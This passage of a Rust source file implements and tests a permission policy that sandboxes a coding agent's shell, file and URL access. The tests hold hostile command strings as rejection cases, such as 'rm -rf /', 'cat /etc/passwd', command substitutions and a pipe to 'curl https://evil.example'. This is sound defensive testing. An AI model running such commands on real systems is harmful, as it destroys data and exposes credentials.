    let mut started = false;
    let mut quote: Option<char> = None;
    let mut chars = line.chars();
    while let Some(c) = chars.next() {
        match quote {
            Some('\'') => {
                if c == '\'' {
                    quote = None;
                } else {
                    cur.push(c);
                }
            }
            Some('"') => match c {
                '"' => quote = None,
                '\\' => {
                    let Some(next) = chars.next() else {
                        return Err(CopilotError::new(
                            FailureKind::Failed,
                            "dangling escape in Copilot agent flags",
                        ));
                    };
                    cur.push(next);
                }
                _ => cur.push(c),
            },
            None => match c {
                '\'' | '"' => {
                    quote = Some(c);
                    started = true;
                }
                '\\' => {
                    let Some(next) = chars.next() else {
                        return Err(CopilotError::new(
                            FailureKind::Failed,
                            "dangling escape in Copilot agent flags",
                        ));
                    };
                    cur.push(next);
                    started = true;
                }
                c if c.is_whitespace() => {
                    if started {
                        out.push(std::mem::take(&mut cur));
                        started = false;
                    }
                }
                _ => {
                    cur.push(c);
                    started = true;
                }
            },
            Some(_) => unreachable!(),
        }
    }
    if quote.is_some() {
        return Err(CopilotError::new(
            FailureKind::Failed,
            "unclosed quote in Copilot agent flags",
        ));
    }
    if started {
        out.push(cur);
    }
    Ok(out)
}

/// Returns `true` when `arg` is a flag commonly requesting recursive directory
/// traversal or symlink dereferencing (`-r`, `-R`, `-L`, `-H`, `--recursive`,
/// `--follow`, `--dereference`, etc.).
fn is_traversal_or_follow_flag(arg: &str) -> bool {
    if !arg.starts_with('-') || arg == "-" || arg == "--" {
        return false;
    }
    if arg.starts_with("--") {
        let name = arg.split_once('=').map_or(arg, |(k, _)| k);
        matches!(
            name,
            "--recursive"
                | "--dereference"
                | "--dereference-command-line"
                | "--dereference-command-line-symlink-to-dir"
                | "--follow"
                | "--follow-symlinks"
        )
    } else {
        let flags = arg[1..].split_once('=').map_or(&arg[1..], |(k, _)| k);
        flags.chars().any(|c| matches!(c, 'r' | 'R' | 'L' | 'H'))
    }
}

/// Reject shell metacharacters and expansions whose runtime arguments could
/// diverge from literal `split_flags` tokenization (command chaining, subshells,
/// parameter/variable expansion, command substitution, globbing, brace/tilde
/// expansion, history expansion, comments, backslash escapes, or control chars).
fn has_forbidden_shell_syntax(cmd: &str) -> bool {
    let mut quote: Option<char> = None;
    for c in cmd.chars() {
        if c.is_control() && !matches!(c, ' ' | '\t') {
            return true;
        }
        match quote {
            Some('\'') => {
                if c == '\'' {
                    quote = None;
                }
            }
            Some('"') => match c {
                '"' => quote = None,
                // Disallow all expansions/escapes inside double quotes so
                // quoted arguments remain strictly literal across POSIX shells
                // and PowerShell/cmd.
                '$' | '`' | '\\' | '!' | '%' => return true,
                _ => {}
            },
            None => match c {
                '\'' | '"' => quote = Some(c),
                ';' | '|' | '&' | '`' | '>' | '<' | '(' | ')' | '{' | '}' | '$' | '*' | '?'
                | '[' | ']' | '~' | '!' | '#' | '%' | '^' | '@' => return true,
                // Reject unquoted backslashes on all platforms (including Windows):
                // `split_flags` treats `\` as an escape while Windows shells treat
                // it as a path separator, so token validation could otherwise diverge
                // from the command actually executed.
                '\\' => return true,
                _ => {}
            },
            Some(_) => unreachable!(),
        }
    }
    quote.is_some()
}

const MAX_SYMLINK_DEPTH: usize = 40;

#[derive(Clone)]
enum PendingComp {
    Prefix(OsString),
    RootDir,
    ParentDir,
    Normal(OsString),
}

fn push_path_front(queue: &mut VecDeque<PendingComp>, path: &Path) {
    let mut comps = Vec::new();
    for c in path.components() {
        match c {
            Component::Prefix(p) => comps.push(PendingComp::Prefix(p.as_os_str().to_os_string())),
            Component::RootDir => comps.push(PendingComp::RootDir),
            Component::CurDir => {}
            Component::ParentDir => comps.push(PendingComp::ParentDir),
            Component::Normal(s) => comps.push(PendingComp::Normal(s.to_os_string())),
        }
    }
    for c in comps.into_iter().rev() {
        queue.push_front(c);
    }
}

/// Resolve `raw` (anchored at canonical `base` if relative) component-by-component
/// in filesystem order, expanding symlinks (including dangling symlinks) before
/// applying subsequent `..` components, and failing closed on symlink loops,
/// `..` after a missing or non-directory component, or unexpected I/O errors.
fn resolve_path_strict(base: &Path, raw: &Path) -> Option<PathBuf> {
    if raw.as_os_str().is_empty() {
        return None;
    }
    let mut queue = VecDeque::new();
    let mut cur = if raw.is_absolute() {
        PathBuf::new()
    } else {
        base.to_path_buf()
    };
    push_path_front(&mut queue, raw);

    let mut in_missing_tail = false;
    let mut symlink_hops = 0usize;

    while let Some(comp) = queue.pop_front() {
        match comp {
            PendingComp::Prefix(p) => {
                cur.push(p);
            }
            PendingComp::RootDir => {
                cur.push(Component::RootDir.as_os_str());
            }
            PendingComp::ParentDir => {
                if in_missing_tail {
                    return None;
                }
                if !std::fs::metadata(&cur).map(|m| m.is_dir()).unwrap_or(false) {
                    return None;
                }
                cur.pop();
            }
            PendingComp::Normal(seg) => {
                if in_missing_tail {
                    cur.push(seg);
                    continue;
                }
                let next = cur.join(&seg);
                match std::fs::symlink_metadata(&next) {
                    Ok(meta) if meta.file_type().is_symlink() => {
                        symlink_hops += 1;
                        if symlink_hops > MAX_SYMLINK_DEPTH {
                            return None;
                        }
                        let target = std::fs::read_link(&next).ok()?;
                        if target.is_absolute() {
                            cur = PathBuf::new();
                        }
                        push_path_front(&mut queue, &target);
                    }
                    Ok(_) => {
                        cur = std::fs::canonicalize(&next).ok()?;
                    }
                    Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
                        in_missing_tail = true;
                        cur = next;
                    }
                    Err(_) => {
                        return None;
                    }
                }
            }
        }
    }

    if cur.as_os_str().is_empty() {
        None
    } else {
        Some(cur)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use copilot_sdk::PermissionDecision;
    use serde_json::json;

    fn is_approved(res: &PermissionResult) -> bool {
        matches!(
            res,
            PermissionResult::Decision {
                decision: PermissionDecision::ApproveOnce(_),
                ..
            }
        )
    }

    fn is_rejected(res: &PermissionResult) -> bool {
        matches!(
            res,
            PermissionResult::Decision {
                decision: PermissionDecision::Reject(_),
                ..
            }
        )
    }

    fn is_user_not_available(res: &PermissionResult) -> bool {
        matches!(
            res,
            PermissionResult::Decision {
                decision: PermissionDecision::UserNotAvailable(_),
                ..
            }
        )
    }

    fn make_req(kind: PermissionRequestKind, inner: Value) -> PermissionRequestData {
        PermissionRequestData {
            kind: Some(kind),
            extra: json!({ "permissionRequest": inner }),
            ..Default::default()
        }
    }

    #[test]
    fn default_flags_roundtrip_into_policy() {
        let dir = std::env::temp_dir().join(format!("sokki-agent-flags-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();

        let flags = default_agent_flags(&["sokki search", "sokki get"]);
        assert!(flags.contains("--workspace-only"));
        assert!(flags.contains("--deny-urls"));
        assert!(flags.contains("sokki search,sokki get"));

        let policy = AgentPolicy::from_flags(&dir, &[], None, Some(&flags)).unwrap();
        assert!(policy.workspace_only);
        assert!(policy.deny_urls);
        assert!(!policy.allow_all);
        assert_eq!(
            policy.allowed_commands,
            vec![
                vec!["sokki".to_string(), "search".to_string()],
                vec!["sokki".to_string(), "get".to_string()],
            ]
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn policy_rejects_unbalanced_or_unknown_flags() {
        let dir = std::env::temp_dir();
        assert!(
            AgentPolicy::from_flags(&dir, &[], None, Some("--allow-commands \"unclosed")).is_err()
        );
        assert!(AgentPolicy::from_flags(&dir, &[], None, Some("--bogus-flag")).is_err());
    }

    #[test]
    fn enforces_workspace_read_and_write_and_blocks_escapes() {
        let root = std::env::temp_dir().join(format!("sokki-agent-ws-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let ws = root.join("workspace");
        let outside = root.join("outside");
        std::fs::create_dir_all(ws.join("sub")).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(outside.join("secret.txt"), "top-secret").unwrap();

        let policy = AgentPolicy::from_flags(&ws, &["sokki search"], None, None).unwrap();

        // Inside workspace: approved.
        let r_ok = make_req(
            PermissionRequestKind::Read,
            json!({ "kind": "read", "path": "sub/notes.md" }),
        );
        assert!(is_approved(&policy.evaluate(&r_ok)));

        let w_ok = make_req(
            PermissionRequestKind::Write,
            json!({ "kind": "write", "fileName": ws.join("sub/draft.md").to_string_lossy() }),
        );
        assert!(is_approved(&policy.evaluate(&w_ok)));

        // Parent traversal outside workspace: rejected.
        let r_escape = make_req(
            PermissionRequestKind::Read,
            json!({ "kind": "read", "path": "../outside/secret.txt" }),
        );
        assert!(is_rejected(&policy.evaluate(&r_escape)));

        let w_escape = make_req(
            PermissionRequestKind::Write,
            json!({ "kind": "write", "fileName": outside.join("pwn.txt").to_string_lossy() }),
        );
        assert!(is_rejected(&policy.evaluate(&w_escape)));

        // Missing path: fail closed.
        let w_missing = make_req(PermissionRequestKind::Write, json!({ "kind": "write" }));
        assert!(is_rejected(&policy.evaluate(&w_missing)));

        // Symlink inside workspace pointing outside: rejected.
        #[cfg(unix)]
        {
            let link = ws.join("escape-link");
            std::os::unix::fs::symlink(&outside, &link).unwrap();
            let r_sym = make_req(
                PermissionRequestKind::Read,
                json!({ "kind": "read", "path": link.join("secret.txt").to_string_lossy() }),
            );
            assert!(is_rejected(&policy.evaluate(&r_sym)));
            let w_sym = make_req(
                PermissionRequestKind::Write,
                json!({ "kind": "write", "fileName": link.join("new.txt").to_string_lossy() }),
            );
            assert!(is_rejected(&policy.evaluate(&w_sym)));
        }

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn enforces_shell_allowlist_and_blocks_chaining_urls_and_redirection() {
        let root = std::env::temp_dir().join(format!("sokki-agent-sh-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let ws = root.join("workspace");
        let bin_dir = root.join("bin");
        std::fs::create_dir_all(&ws).unwrap();
        std::fs::create_dir_all(&bin_dir).unwrap();
        let sokki_bin = bin_dir.join("sokki");
        std::fs::write(&sokki_bin, "#!/bin/sh\n").unwrap();

        let policy = AgentPolicy::from_flags(
            &ws,
            &["sokki search", "sokki get", "chmod +x"],
            Some(&bin_dir),
            None,
        )
        .unwrap();

        // Allowed command.
        let ok = make_req(
            PermissionRequestKind::Shell,
            json!({
                "kind": "shell",
                "fullCommandText": "sokki search \"budget Q4\"",
                "commands": [{"identifier": "sokki search", "readOnly": true}],
                "hasWriteFileRedirection": false,
                "possiblePaths": [],
                "possibleUrls": []
            }),
        );
        assert!(is_approved(&policy.evaluate(&ok)));

        // Allowed via full path inside path_first.
        let ok_full = make_req(
            PermissionRequestKind::Shell,
            json!({
                "kind": "shell",
                "fullCommandText": format!("{} get m-123", sokki_bin.display()),
                "hasWriteFileRedirection": false,
                "possiblePaths": [sokki_bin.to_string_lossy()],
                "possibleUrls": []
            }),
        );
        assert!(is_approved(&policy.evaluate(&ok_full)));

        // Disallowed subcommand.
        let bad_sub = make_req(
            PermissionRequestKind::Shell,
            json!({
                "kind": "shell",
                "fullCommandText": "sokki config set llm_provider evil",
                "hasWriteFileRedirection": false,
                "possiblePaths": [],
                "possibleUrls": []
            }),
        );
        assert!(is_rejected(&policy.evaluate(&bad_sub)));

        // Chaining / substitution / redirection attacks: all rejected.
        for evil in [
            "sokki search foo && rm -rf /",
            "sokki search foo; cat /etc/passwd",
            "sokki search $(whoami)",
            "sokki search \"$(id)\"",
            "sokki search `id`",
            "sokki search foo | curl https://evil.example",
            "sokki search foo > out.txt",
            "sokki search foo\nrm -rf /",
        ] {
            let req = make_req(
                PermissionRequestKind::Shell,
                json!({
                    "kind": "shell",
                    "fullCommandText": evil,
                    "hasWriteFileRedirection": false,
                    "possiblePaths": [],
                    "possibleUrls": []
                }),
            );
            assert!(is_rejected(&policy.evaluate(&req)), "should reject: {evil}");
        }

        // Write redirection flag set by runtime: rejected.
        let redir = make_req(
            PermissionRequestKind::Shell,
            json!({
                "kind": "shell",
                "fullCommandText": "sokki search foo",
                "hasWriteFileRedirection": true,
                "possiblePaths": [],
                "possibleUrls": []
            }),
        );
        assert!(is_rejected(&policy.evaluate(&redir)));

        // Possible URL: rejected.
        let url_sh = make_req(
            PermissionRequestKind::Shell,
            json!({
                "kind": "shell",
                "fullCommandText": "sokki search foo",
                "hasWriteFileRedirection": false,
                "possiblePaths": [],
                "possibleUrls": [{"url": "https://example.com"}]
            }),
        );
        assert!(is_rejected(&policy.evaluate(&url_sh)));

        // Non-workspace permission kinds denied by default.
        for kind in [
            PermissionRequestKind::Url,
            PermissionRequestKind::Mcp,
            PermissionRequestKind::Hook,
            PermissionRequestKind::Memory,
            PermissionRequestKind::ExtensionLaunch,
            PermissionRequestKind::Unknown,
        ] {
            let req = make_req(kind, json!({}));
            assert!(is_rejected(&policy.evaluate(&req)));
        }

        // Managed policy requires human -> UserNotAvailable even under --allow-all.
        let allow_all = AgentPolicy::from_flags(&ws, &[], None, Some("--allow-all")).unwrap();
        let mut managed = make_req(
            PermissionRequestKind::Read,
            json!({ "kind": "read", "path": "/etc/hosts" }),
        );
        managed.managed_approval_required = Some(true);
        assert!(is_user_not_available(&allow_all.evaluate(&managed)));

        let _ = std::fs::remove_dir_all(&root);
    }

    #[cfg(unix)]
    #[test]
    fn mock_agent_end_to_end_handles_permission_callbacks_and_schema() {
        use std::os::unix::fs::PermissionsExt;

        let root = std::env::temp_dir().join(format!("sokki-agent-e2e-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let ws = root.join("ws");
        std::fs::create_dir_all(&ws).unwrap();
        let decision_log = root.join("decisions.json");
        let bin = root.join("mock-agent-copilot");

        let script = format!(
            r#"#!/usr/bin/env python3
import json, os, sys

def send(obj):
    data = json.dumps(obj).encode("utf-8")
    sys.stdout.buffer.write(f"Content-Length: {{len(data)}}\r\n\r\n".encode("ascii") + data)
    sys.stdout.buffer.flush()

def read_msg():
    headers = {{}}
    while True:
        line = sys.stdin.buffer.readline()
        if not line:
            return None
        if line in (b"\r\n", b"\n"):
            break
        if b":" in line:
            k, v = line.decode("ascii").split(":", 1)
            headers[k.strip().lower()] = v.strip()
    n = int(headers.get("content-length", "0"))
    if n <= 0:
        return None
    return json.loads(sys.stdin.buffer.read(n).decode("utf-8"))

decisions = {{}}
pending = {{}}

def wait_response(expected_id):
    while True:
        msg = read_msg()
        if msg is None:
            return None
        if msg.get("id") == expected_id and "result" in msg:
            return msg["result"]
        if msg.get("method") == "session.permissions.handlePendingPermissionRequest":
            p = msg.get("params") or {{}}
            decisions[p.get("requestId")] = p.get("result")
            send({{"jsonrpc": "2.0", "id": msg.get("id"), "result": {{"success": True}}}})
            if p.get("requestId") == expected_id:
                return p.get("result")

while True:
    msg = read_msg()
    if msg is None:
        break
    mid = msg.get("id")
    method = msg.get("method")
    params = msg.get("params") or {{}}
    if method == "ping":
        send({{"jsonrpc": "2.0", "id": mid, "result": {{"message": "pong", "timestamp": 1, "protocolVersion": {proto}}}}})
    elif method == "connect":
        send({{"jsonrpc": "2.0", "id": mid, "result": {{"ok": True, "protocolVersion": {proto}, "version": "1.0.128-mock"}}}})
    elif method == "session.create":
        sid = params.get("sessionId") or "agent-1"
        send({{"jsonrpc": "2.0", "id": mid, "result": {{"sessionId": sid}}}})
    elif method == "session.sendAndWait":
        sid = params.get("sessionId")
        has_schema = "responseSchema" in params or "responseFormat" in params
        # Emit two permission requests: one allowed inside workspace, one denied outside.
        send({{
            "jsonrpc": "2.0",
            "method": "session.event",
            "params": {{
                "sessionId": sid,
                "event": {{
                    "id": "pe-1",
                    "timestamp": "2026-12-16T00:00:00Z",
                    "type": "permission.requested",
                    "data": {{
                        "requestId": "perm-ok",
                        "permissionRequest": {{
                            "kind": "shell",
                            "fullCommandText": "sokki search budget",
                            "canOfferSessionApproval": False,
                            "commands": [{{"identifier": "sokki search", "readOnly": True}}],
                            "hasWriteFileRedirection": False,
                            "intention": "search meetings",
                            "possiblePaths": [],
                            "possibleUrls": []
                        }}
                    }}
                }}
            }}
        }})
        wait_response("perm-ok")
        send({{
            "jsonrpc": "2.0",
            "method": "session.event",
            "params": {{
                "sessionId": sid,
                "event": {{
                    "id": "pe-2",
                    "timestamp": "2026-12-16T00:00:00Z",
                    "type": "permission.requested",
                    "data": {{
                        "requestId": "perm-deny",
                        "permissionRequest": {{
                            "kind": "shell",
                            "fullCommandText": "rm -rf /",
                            "canOfferSessionApproval": False,
                            "commands": [{{"identifier": "rm", "readOnly": False}}],
                            "hasWriteFileRedirection": False,
                            "intention": "bad",
                            "possiblePaths": [],
                            "possibleUrls": []
                        }}
                    }}
                }}
            }}
        }})
        wait_response("perm-deny")
        with open({decision_log:?}, "w", encoding="utf-8") as f:
            json.dump(decisions, f)
        payload = json.dumps({{"items": [], "schema": has_schema}})
        send({{
            "jsonrpc": "2.0",
            "id": mid,
            "result": {{
                "aborted": False,
                "messageId": "m-1",
                "response": {{
                    "id": "e1",
                    "timestamp": "2026-12-16T00:00:00Z",
                    "type": "assistant.message",
                    "data": {{"messageId": "m-1", "content": payload, "model": "gpt-5.4"}},
                }},
            }},
        }})
    elif mid is not None:
        send({{"jsonrpc": "2.0", "id": mid, "result": {{"ok": True, "success": True}}}})
"#,
            decision_log = decision_log.to_string_lossy().as_ref(),
            proto = copilot_sdk::SDK_PROTOCOL_VERSION,
        );
        std::fs::write(&bin, script).unwrap();
        std::fs::set_permissions(&bin, std::fs::Permissions::from_mode(0o755)).unwrap();

        let schema = json!({"type": "object", "properties": {"items": {"type": "array"}}});
        let req = Request {
            binary: &bin,
            model: "gpt-5.4",
            system: "You are a Sokki workflow agent.",
            prompt: "Prepare tasks.",
            schema: Some(&schema),
            timeout: Duration::from_secs(15),
            background: false,
            env_path: None,
        };
        let agent = AgentOptions {
            dir: &ws,
            commands: &["sokki search"],
            path_first: None,
            flags: None,
        };
        let ans = crate::run_agent(&req, &agent).expect("agent run");
        let parsed: Value = serde_json::from_str(&ans.text).unwrap();
        assert_eq!(parsed["schema"], Value::Bool(true));

        let logged: Value =
            serde_json::from_str(&std::fs::read_to_string(&decision_log).unwrap()).unwrap();
        assert_eq!(logged["perm-ok"]["kind"], "approve-once");
        assert_eq!(logged["perm-deny"]["kind"], "reject");

        let _ = std::fs::remove_dir_all(&root);
    }

    #[cfg(unix)]
    #[test]
    fn path_containment_blocks_symlink_dotdot_dangling_and_missing_parent_escapes() {
        use std::os::unix::fs::symlink;

        let root = std::env::temp_dir().join(format!(
            "sokki-copilot-agent-path-strict-{}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&root);
        let ws = root.join("ws");
        let outside = root.join("outside");
        let outside_sub = outside.join("sub");
        std::fs::create_dir_all(&ws).unwrap();
        std::fs::create_dir_all(&outside_sub).unwrap();
        std::fs::write(outside.join("secret.txt"), "top-secret").unwrap();

        // 1. Symlink inside workspace pointing to outside/sub, followed by `../secret.txt`.
        let link_to_sub = ws.join("link");
        symlink(&outside_sub, &link_to_sub).unwrap();

        // 2. Dangling absolute symlink pointing to an outside file that doesn't exist yet.
        let dangling_abs = ws.join("dangling_abs");
        symlink(outside.join("new_abs.txt"), &dangling_abs).unwrap();

        // 3. Dangling relative symlink pointing outside workspace.
        let dangling_rel = ws.join("dangling_rel");
        symlink("../outside/new_rel.txt", &dangling_rel).unwrap();

        // 4. Dangling symlink loop.
        let loop_a = ws.join("loop_a");
        let loop_b = ws.join("loop_b");
        symlink(&loop_b, &loop_a).unwrap();
        symlink(&loop_a, &loop_b).unwrap();

        let policy = AgentPolicy::from_flags(&ws, &["sokki search"], None, None).unwrap();

        // Lexical stripping of `link/..` would wrongly leave `ws/secret.txt`!
        let symlink_dotdot = ws.join("link").join("..").join("secret.txt");
        assert!(is_rejected(&policy.evaluate(&make_req(
            PermissionRequestKind::Read,
            json!({"path": symlink_dotdot.to_string_lossy()}),
        ))));
        assert!(is_rejected(&policy.evaluate(&make_req(
            PermissionRequestKind::Write,
            json!({"fileName": "link/../pwn.txt"}),
        ))));

        // Dangling symlinks must be denied for both Read and Write!
        for path in [
            dangling_abs.to_string_lossy().into_owned(),
            dangling_rel.to_string_lossy().into_owned(),
            "dangling_abs".to_string(),
            "dangling_rel".to_string(),
        ] {
            assert!(
                is_rejected(&policy.evaluate(&make_req(
                    PermissionRequestKind::Write,
                    json!({"fileName": path}),
                ))),
                "dangling symlink write must be rejected: {path}"
            );
            assert!(
                is_rejected(&policy.evaluate(&make_req(
                    PermissionRequestKind::Read,
                    json!({"path": path}),
                ))),
                "dangling symlink read must be rejected: {path}"
            );
        }

        // `..` after a nonexistent segment must fail closed.
        assert!(is_rejected(&policy.evaluate(&make_req(
            PermissionRequestKind::Write,
            json!({"fileName": "nonexistent/../inside.txt"}),
        ))));

        // Symlink loop must fail closed without hanging.
        assert!(is_rejected(&policy.evaluate(&make_req(
            PermissionRequestKind::Read,
            json!({"path": loop_a.to_string_lossy()}),
        ))));

        // Legitimate new nested paths inside workspace remain approved.
        assert!(is_approved(&policy.evaluate(&make_req(
            PermissionRequestKind::Write,
            json!({"fileName": ws.join("reports/2026/summary.md").to_string_lossy()}),
        ))));
        assert!(is_approved(&policy.evaluate(&make_req(
            PermissionRequestKind::Write,
            json!({"fileName": "nested/draft.md"}),
        ))));

        let _ = std::fs::remove_dir_all(&root);
    }

    #[cfg(unix)]
    #[test]
    fn shell_syntax_rejects_expansions_globs_escapes_and_out_of_workspace_args() {
        use std::os::unix::fs::symlink;

        let root = std::env::temp_dir().join(format!(
            "sokki-copilot-agent-shell-strict-{}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&root);
        let ws = root.join("ws");
        let outside = root.join("outside");
        std::fs::create_dir_all(&ws).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(outside.join("script.sh"), "#!/bin/sh\n").unwrap();
        symlink(outside.join("script.sh"), ws.join("escape_link")).unwrap();

        let policy = AgentPolicy::from_flags(
            &ws,
            &["sokki search", "sokki meetings", "chmod +x"],
            None,
            None,
        )
        .unwrap();

        // Expansions, globs, tilde, braces, comments, escapes, history, Windows %VAR%, and outside paths.
        let blocked = [
            "sokki search $HOME",
            r#"sokki search "$HOME""#,
            r#"sokki search "a\"b""#,
            "sokki search ~/secret",
            "sokki search *",
            "sokki search a?b",
            "sokki search [a-z]",
            "sokki search {a,b}",
            "sokki search foo # comment",
            "sokki search !1",
            r"s\okki search ok",
            "sokki search %USERPROFILE%",
            "chmod +x ../outside/script.sh",
            "chmod +x /etc/passwd",
            "chmod +x escape_link",
            "sokki meetings --output=/etc/passwd",
        ];
        for cmd in blocked {
            assert!(
                is_rejected(&policy.evaluate(&make_req(
                    PermissionRequestKind::Shell,
                    json!({"fullCommandText": cmd}),
                ))),
                "expected shell command to be rejected: {cmd}"
            );
        }

        // Valid literal queries, single-quoted `$`, `--flag=value`, and in-workspace paths remain approved
        // in a clean workspace free of external symlinks.
        let clean_ws = root.join("clean_ws");
        std::fs::create_dir_all(&clean_ws).unwrap();
        let clean_policy = AgentPolicy::from_flags(
            &clean_ws,
            &["sokki search", "sokki meetings", "chmod +x"],
            None,
            None,
        )
        .unwrap();
        let allowed = [
            r#"sokki search "budget Q4""#,
            "sokki search 'budget $100'",
            "sokki meetings --limit=10",
            r#"sokki search "Q3/Q4""#,
            "chmod +x run.sh",
        ];
        for cmd in allowed {
            assert!(
                is_approved(&clean_policy.evaluate(&make_req(
                    PermissionRequestKind::Shell,
                    json!({"fullCommandText": cmd}),
                ))),
                "expected shell command to be approved: {cmd}"
            );
        }

        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn policy_flag_overrides_work_individually_and_in_combination() {
        let root = std::env::temp_dir().join(format!(
            "sokki-copilot-agent-overrides-{}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&root);
        let ws = root.join("ws");
        let outside = root.join("outside");
        std::fs::create_dir_all(&ws).unwrap();
        std::fs::create_dir_all(&outside).unwrap();

        let read_ws = make_req(
            PermissionRequestKind::Read,
            json!({"path": ws.join("a.txt").to_string_lossy()}),
        );
        let read_out = make_req(
            PermissionRequestKind::Read,
            json!({"path": outside.join("b.txt").to_string_lossy()}),
        );
        let write_ws = make_req(
            PermissionRequestKind::Write,
            json!({"fileName": ws.join("a.txt").to_string_lossy()}),
        );
        let shell_search = make_req(
            PermissionRequestKind::Shell,
            json!({"fullCommandText": "sokki search foo"}),
        );
        let shell_git = make_req(
            PermissionRequestKind::Shell,
            json!({"fullCommandText": "git status"}),
        );
        let url_req = make_req(
            PermissionRequestKind::Url,
            json!({"url": "https://example.com"}),
        );

        // --allow-tools Read only
        let read_only =
            AgentPolicy::from_flags(&ws, &["sokki search"], None, Some("--allow-tools Read"))
                .unwrap();
        assert!(is_approved(&read_only.evaluate(&read_ws)));
        assert!(is_rejected(&read_only.evaluate(&write_ws)));
        assert!(is_rejected(&read_only.evaluate(&shell_search)));

        // --allow-tools Read,Edit (write allowed, shell denied)
        let read_edit = AgentPolicy::from_flags(
            &ws,
            &["sokki search"],
            None,
            Some("--allow-tools Read,Edit"),
        )
        .unwrap();
        assert!(is_approved(&read_edit.evaluate(&read_ws)));
        assert!(is_approved(&read_edit.evaluate(&write_ws)));
        assert!(is_rejected(&read_edit.evaluate(&shell_search)));

        // --allow-tools Bash only
        let bash_only =
            AgentPolicy::from_flags(&ws, &["sokki search"], None, Some("--allow-tools Bash"))
                .unwrap();
        assert!(is_rejected(&bash_only.evaluate(&read_ws)));
        assert!(is_rejected(&bash_only.evaluate(&write_ws)));
        assert!(is_approved(&bash_only.evaluate(&shell_search)));

        // --allow-all-paths vs --allow-all-paths --workspace-only (last flag wins)
        let all_paths =
            AgentPolicy::from_flags(&ws, &["sokki search"], None, Some("--allow-all-paths"))
                .unwrap();
        assert!(is_approved(&all_paths.evaluate(&read_out)));
        let back_to_ws = AgentPolicy::from_flags(
            &ws,
            &["sokki search"],
            None,
            Some("--allow-all-paths --workspace-only"),
        )
        .unwrap();
        assert!(is_rejected(&back_to_ws.evaluate(&read_out)));

        // --allow-urls vs --allow-urls --deny-urls (last flag wins)
        let allow_urls =
            AgentPolicy::from_flags(&ws, &["sokki search"], None, Some("--allow-urls")).unwrap();
        assert!(is_approved(&allow_urls.evaluate(&url_req)));
        let back_to_deny_urls = AgentPolicy::from_flags(
            &ws,
            &["sokki search"],
            None,
            Some("--allow-urls --deny-urls"),
        )
        .unwrap();
        assert!(is_rejected(&back_to_deny_urls.evaluate(&url_req)));

        // --allow-commands replaces defaults; --allow-cmd appends
        let replaced = AgentPolicy::from_flags(
            &ws,
            &["sokki search"],
            None,
            Some("--allow-commands \"git status\""),
        )
        .unwrap();
        assert!(is_rejected(&replaced.evaluate(&shell_search)));
        assert!(is_approved(&replaced.evaluate(&shell_git)));

        let appended = AgentPolicy::from_flags(
            &ws,
            &["sokki search"],
            None,
            Some("--allow-cmd \"git status\""),
        )
        .unwrap();
        assert!(is_approved(&appended.evaluate(&shell_search)));
        assert!(is_approved(&appended.evaluate(&shell_git)));

        // --allow-all approves outside paths, arbitrary shell, URLs, but still
        // yields UserNotAvailable on managed_approval_required.
        let allow_all = AgentPolicy::from_flags(&ws, &[], None, Some("--allow-all")).unwrap();
        assert!(is_approved(&allow_all.evaluate(&read_out)));
        assert!(is_approved(&allow_all.evaluate(&shell_git)));
        assert!(is_approved(&allow_all.evaluate(&url_req)));
        let mut managed = make_req(
            PermissionRequestKind::Shell,
            json!({"fullCommandText": "git status"}),
        );
        managed.managed_approval_required = Some(true);
        assert!(is_user_not_available(&allow_all.evaluate(&managed)));

        let _ = std::fs::remove_dir_all(&root);
    }

    // Shell workingDirectory / cwd / resolvedWorkingDirectory relative to
    // workspace subdirectory and escape attempts, plus short option bundles with
    // embedded path markers (`-C/etc`, `-f../secret`, `-o~/x`).
    #[test]
    fn shell_policy_resolves_relative_args_against_working_directory_and_blocks_short_option_paths()
    {
        let root =
            std::env::temp_dir().join(format!("sokki-copilot-agent-cwd-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let ws = root.join("workspace");
        let sub = ws.join("sub");
        let outside = root.join("outside");
        std::fs::create_dir_all(&sub).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(ws.join("root-note.md"), "ok").unwrap();
        std::fs::write(sub.join("local.md"), "ok").unwrap();
        std::fs::write(outside.join("secret.txt"), "secret").unwrap();

        #[cfg(unix)]
        {
            std::os::unix::fs::symlink(outside.join("secret.txt"), sub.join("sublink")).unwrap();
        }

        let policy = AgentPolicy::from_flags(&ws, &["sokki search"], None, None).unwrap();

        // Working directory outside workspace via `workingDirectory` or `cwd` is rejected.
        for key in ["resolvedWorkingDirectory", "workingDirectory", "cwd"] {
            let req = make_req(
                PermissionRequestKind::Shell,
                json!({
                    key: outside.to_string_lossy(),
                    "fullCommandText": "sokki search foo"
                }),
            );
            assert!(
                is_rejected(&policy.evaluate(&req)),
                "shell {key} outside workspace must be rejected"
            );
        }

        // In `ws/sub`, `../root-note.md` resolves to `ws/root-note.md` (inside workspace -> allowed),
        // while `../../outside/secret.txt` escapes workspace (-> rejected).
        let ok_parent = make_req(
            PermissionRequestKind::Shell,
            json!({
                "workingDirectory": sub.to_string_lossy(),
                "fullCommandText": "sokki search ../root-note.md"
            }),
        );
        assert!(is_approved(&policy.evaluate(&ok_parent)));

        let escape_parent = make_req(
            PermissionRequestKind::Shell,
            json!({
                "workingDirectory": sub.to_string_lossy(),
                "fullCommandText": "sokki search ../../outside/secret.txt"
            }),
        );
        assert!(is_rejected(&policy.evaluate(&escape_parent)));

        // Symlink inside `ws/sub` pointing outside workspace must be rejected when cwd is `ws/sub`.
        #[cfg(unix)]
        {
            let sub_symlink = make_req(
                PermissionRequestKind::Shell,
                json!({
                    "cwd": sub.to_string_lossy(),
                    "fullCommandText": "sokki search sublink"
                }),
            );
            assert!(
                is_rejected(&policy.evaluate(&sub_symlink)),
